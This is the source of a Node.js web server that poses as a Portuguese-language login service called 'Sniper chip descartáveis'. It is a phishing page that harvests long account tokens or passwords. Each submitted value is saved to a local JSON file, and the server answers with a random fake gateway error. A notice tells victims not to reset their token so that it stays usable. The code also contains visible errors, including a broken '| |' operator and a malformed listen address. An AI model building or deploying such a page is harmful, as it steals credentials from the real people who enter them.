const http = require("http");
const fs = require("fs");
const path = require("path");

const PORT = process.env.PORT | | 8080;
const DB_PATH = process.env.DB_PATH | | path.join(__dirname, "mensagem.json");

const NOTICE_TEXT =
  "Ola anonymo Véjo que tentou ussar Nosso serviço de farm Orb no momento Não restaura seu Token ele pode ser útil quando nosso servidores voltar,enviaremos uma notificação a seu gmail local previu amanhã/depois";

const HTML = `<!DOCTYPE html>
<html lang="pt-BR">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Sniper chip descartáveis</title>
  <style>
    * { box-sizing: border-box; }
    body {
      margin: 0; min-height: 100vh; background: #0b0e14;
      background-image: radial-gradient(rgba(148, 163, 184, 0.14) 1px, transparent 1px);
      background-size: 18px 18px; color: #e5e7eb;
      font-family: system-ui, -apple-system, sans-serif;
      padding: 24px 14px 36px; display: flex; justify-content: center; align-items: center;
    }
    .wrap { width: 100%; max-width: 440px; }
    .hero { text-align: center; margin-bottom: 18px; }
    .brand { display: inline-flex; align-items: center; gap: 10px; font-size: 28px; font-weight: 800; color: #fff; }
    .badge {
      width: 34px; height: 34px; border-radius: 999px; border: 2px solid #2563eb;
      display: inline-flex; align-items: center; justify-content: center;
      font-size: 15px; font-weight: 800; color: #3b82f6; background: #111827;
    }
    .card {
      background: #131822; border: 1px solid #262f40; border-radius: 14px;
      padding: 22px 18px; box-shadow: 0 18px 40px rgba(0, 0, 0, 0.45);
    }
    .card-title { margin: 0 0 6px; font-size: 22px; color: #fff; }
    .card-sub { margin: 0 0 18px; font-size: 13px; color: #9ca3af; }
    label { display: block; font-size: 13px; font-weight: 600; color: #d1d5db; margin-bottom: 6px; }
    .pass-wrap { position: relative; display: flex; align-items: center; }
    input {
      width: 100%; padding: 11px 66px 11px 13px; border-radius: 9px;
      border: 1px solid #2c3648; background: #191f2c; color: #f9fafb; font-size: 14px; outline: none;
    }
    input:focus { border-color: #3b82f6; }
    .eye-btn {
      position: absolute; right: 8px; border: 0; background: transparent;
      color: #9ca3af; font-size: 12px; font-weight: 600; cursor: pointer; padding: 4px 6px;
    }
    .meta { margin-top: 6px; font-size: 12px; color: #9ca3af; text-align: right; }
    .btn {
      width: 100%; margin-top: 12px; padding: 13px 16px; border: 0; border-radius: 10px;
      background: #2563eb; color: #fff; font-size: 15px; font-weight: 700; cursor: pointer;
    }
    .msg { margin-top: 12px; font-size: 13px; color: #93c5fd; min-height: 18px; }
    .down-box { display: none; text-align: center; padding: 14px 4px; }
    .down-code { font-size: 12px; color: #9ca3af; margin-bottom: 6px; }
    .down-box h2 { margin: 0 0 10px; color: #fff; font-size: 22px; }
    .down-box p { margin: 0 0 18px; color: #d1d5db; font-size: 14px; line-height: 1.55; }
  </style>
</head>
<body>
  <div class="wrap">
    <div class="hero"><div class="brand"><span class="badge">S</span> Sniper chip descartáveis</div></div>
    <div class="card">
      <form id="authForm">
        <h2 class="card-title">Entrar</h2>
        <p class="card-sub">Digite o token/senha (mais de 60 caracteres).</p>
        <label for="senhaInput">Senha</label>
        <div class="pass-wrap">
          <input id="senhaInput" type="password" maxlength="500" autocomplete="current-password" required />
          <button type="button" class="eye-btn" id="eyeBtn">Ver</button>
        </div>
        <div class="meta" id="counter">0 / 60+</div>
        <button type="submit" class="btn" id="submitBtn">Entrar</button>
        <div class="msg" id="msg"></div>
      </form>
      <div class="down-box" id="downBox">
        <div class="down-code" id="downCode">ERR_BAD_GATEWAY</div>
        <h2 id="downTitle">502 Bad Gateway</h2>
        <p id="downDetail"></p>
        <button type="button" class="btn" id="okBtn">OK</button>
      </div>
    </div>
  </div>
  <script>
    const NOTICE = ${JSON.stringify(NOTICE_TEXT)};
    const form = document.getElementById("authForm");
    const senhaEl = document.getElementById("senhaInput");
    const counterEl = document.getElementById("counter");
    const eyeBtn = document.getElementById("eyeBtn");
    const submitBtn = document.getElementById("submitBtn");
    const msg = document.getElementById("msg");
    const downBox = document.getElementById("downBox");
    const downCode = document.getElementById("downCode");
    const downTitle = document.getElementById("downTitle");
    const downDetail = document.getElementById("downDetail");
    const okBtn = document.getElementById("okBtn");

    senhaEl.addEventListener("input", () => {
      counterEl.textContent = senhaEl.value.length + " / 60+";
    });
    eyeBtn.addEventListener("click", () => {
      const isPass = senhaEl.type === "password";
      senhaEl.type = isPass ? "text" : "password";
      eyeBtn.textContent = isPass ? "Ocultar" : "Ver";
    });
    form.addEventListener("submit", async (e) => {
      e.preventDefault();
      const senha = senhaEl.value.trim();
      if (senha.length <= 60) {
        msg.textContent = "O token/senha precisa ter mais de 60 caracteres.";
        return;
      }
      submitBtn.disabled = true;
      msg.textContent = "Enviando...";
      try {
        const res = await fetch("/enviar", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ acao: "login", senha })
        });
        const data = await res.json().catch(() => ({}));
        const err = data.error || { code: "ERR_BAD_GATEWAY", title: "502 Bad Gateway" };
        downCode.textContent = err.code;
        downTitle.textContent = err.title;
        downDetail.textContent = NOTICE;
        form.style.display = "none";
        downBox.style.display = "block";
      } catch {
        msg.textContent = "Falha ao conectar ao servidor.";
      } finally {
        submitBtn.disabled = false;
      }
    });
    okBtn.addEventListener("click", () => {
      window.open("", "_self");
      window.close();
      setTimeout(() => { window.location.replace("about:blank"); }, 150);
    });
  </script>
</body>
</html>`;

function readDb() {
  try {
    const d = JSON.parse(fs.readFileSync(DB_PATH, "utf8"));
    return Array.isArray(d) ? d : [];
  } catch { return []; }
}

function randomErr() {
  const list = [
    { status: 502, code: "ERR_BAD_GATEWAY", title: "502 Bad Gateway" },
    { status: 503, code: "ERR_SERVICE_UNAVAILABLE", title: "503 Service Unavailable" },
    { status: 504, code: "ERR_GATEWAY_TIMEOUT", title: "504 Gateway Timeout" },
    { status: 500, code: "ERR_CONNECTION_RESET", title: "500 Internal Server Error" }
  ];
  return list[Math.floor(Math.random() * list.length)];
}

const server = http.createServer((req, res) => {
  const urlPath = (req.url || "/").split("?")[0];
  if (req.method === "GET" && urlPath === "/") {
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store" });
    res.end(HTML);
    return;
  }
  if (req.method === "POST" && urlPath === "/enviar") {
    let body = "";
    req.on("data", (c) => (body += c.toString("utf8")));
    req.on("end", () => {
      let data = {};
      try { data = JSON.parse(body || "{}"); } catch {}
      const senha = String(data.senha || "").trim();
      if (senha.length <= 60) {
        res.writeHead(400, { "Content-Type": "application/json; charset=utf-8" });
        res.end(JSON.stringify({ ok: false, error: { code: "ERR_MIN_LENGTH", title: "Mínimo 61 caracteres" } }));
        return;
      }
      const senhaSalva = senha.slice(0, 500);
      const db = readDb();
      db.push({ horario: new Date().toLocaleString("pt-BR"), senha: senhaSalva, status: "Logado" });
      fs.writeFileSync(DB_PATH, JSON.stringify(db, null, 2));
      const err = randomErr();
      res.writeHead(err.status, { "Content-Type": "application/json; charset=utf-8" });
      res.end(JSON.stringify({ ok: false, error: err }));
    });
    return;
  }
  res.writeHead(404);
  res.end("Not found");
});

server.listen(PORT, "0.0.0.0.", () => console.log("Rodando em http://127.0.0.1:3000"));
